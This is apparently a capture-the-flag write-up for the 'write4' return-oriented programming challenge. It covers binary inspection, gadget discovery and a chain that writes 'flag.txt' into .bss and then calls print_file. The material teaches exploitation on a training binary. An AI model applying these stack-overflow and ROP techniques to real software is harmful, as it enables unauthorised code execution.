## Binary Information
- `file`
```
└─$ file ./write4 
./write4: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=4cbaee0791e9daa7dcc909399291b57ffaf4ecbe, not stripped
```
- `pwn checksec`
```
└─$ pwn checksec ./write4 
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
```
- `objdump` show that in this challenge there is new function import from given libc. `print_file` is used to print content of the file specified the name as a first argument. 
For this challenge there is no '/bin/cat flat.txt' and 'flag.txt' in binary at all. However, we were given an interesting gadget. From this gadget we have the ability to do arbitrary write so we can write `flag.txt` string by ourselve.
```
└─$ objdump -d -M intel ./write4

0000000000400510 <print_file@plt>:

0000000000400617 <usefulFunction>:
  ...
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
  ...

0000000000400628 <usefulGadgets>:
  400628:       4d 89 3e                mov    QWORD PTR [r14],r15
  40062b:       c3                      ret
```
As you can see, this gadget play with `r14` and `r15` so we need to find other gadget that can be used to set these two register. In addition, we also need the gadget that can set the first argument which is `rdi`

- `ROPgadget`
```
└─$ ROPgadget --binary ./write4 | grep  "pop"

0x0000000000400690 : pop r14 ; pop r15 ; ret
0x0000000000400693 : pop rdi ; ret
```

Now we already have the important component for rop chain:
- `0x400510` : print_file@plt
- `0x400628` : mov_ret
- `0x400690` : pop_r14_r15
- `0x400693` : pop_rdi

## Exploit
The goal is to write the string `flag.txt` some where in the binary then call `print_file` with the address where that strings placed. The question is where we should write `flag.txt`.

In the binary there is a section which, most of the time, is a first place target for arbitrary write. It is `.bss` section. This section is used to store the data of global variables that the value was uninitialize or initialize to be zero at the time the program start. In general, most of this section contains 0x0000... since the program start until it terminate.

- `gdb`
```
pwndbg> info file
...
0x0000000000601038 - 0x0000000000601040 is .bss
...
pwndbg> x/5gx 0x601038
0x601038 <completed.7698>:      0x0000000000000000      0x0000000000000000
0x601048:       0x0000000000000000      0x0000000000000000
0x601058:       0x0000000000000000
```
From this I choose:
- `0x601048` : .bss

To exploit this binary we'll :
- `r14` = bss
- `r15` = b'flag.txt'
- write
- `rdi` = bss
- call `print_file`

After send the payload it'll look like this.

![picture](./images/stack.jpg)

Here is the result.

![result](./images/result.png)